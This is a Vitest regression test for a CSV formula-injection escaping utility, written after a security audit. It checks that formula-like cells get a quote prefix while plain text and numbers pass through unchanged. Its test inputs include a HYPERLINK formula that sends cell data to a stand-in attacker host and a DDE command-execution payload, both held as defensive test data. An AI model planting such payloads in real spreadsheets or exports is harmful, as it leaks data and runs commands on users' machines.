/** 20261114（审计 H5）：CSV 公式注入防护回归测试 */
import { describe, expect, it } from 'vitest';
import { escapeCsvFormula } from '@/utils/csv';

describe('escapeCsvFormula', () => {
  it('普通文本原样返回', () => {
    expect(escapeCsvFormula('张三')).toBe('张三');
    expect(escapeCsvFormula('订单号 2026-001')).toBe('订单号 2026-001');
    expect(escapeCsvFormula('')).toBe('');
    expect(escapeCsvFormula('a=b')).toBe('a=b');
  });

  it.each([
    '=1+1',
    '=HYPERLINK("https://evil.example/?d="&A1,"详情")',
    "=cmd|' /C calc'!A0",
    '+SUM(A1:A2)',
    '-1+2',
    '@SUM(1)',
    '\t=1+1',
    '\r=1+1',
    '  =1+1',
    '\u0001=1+1'
  ])('公式型输入 %j 加单引号前缀', input => {
    expect(escapeCsvFormula(input)).toBe(`'${input}`);
  });

  it('纯数字保持数值语义（负数、小数、科学计数法不误伤）', () => {
    expect(escapeCsvFormula('-42')).toBe('-42');
    expect(escapeCsvFormula('+3.14')).toBe('+3.14');
    expect(escapeCsvFormula('-1.2E+3')).toBe('-1.2E+3');
  });
});
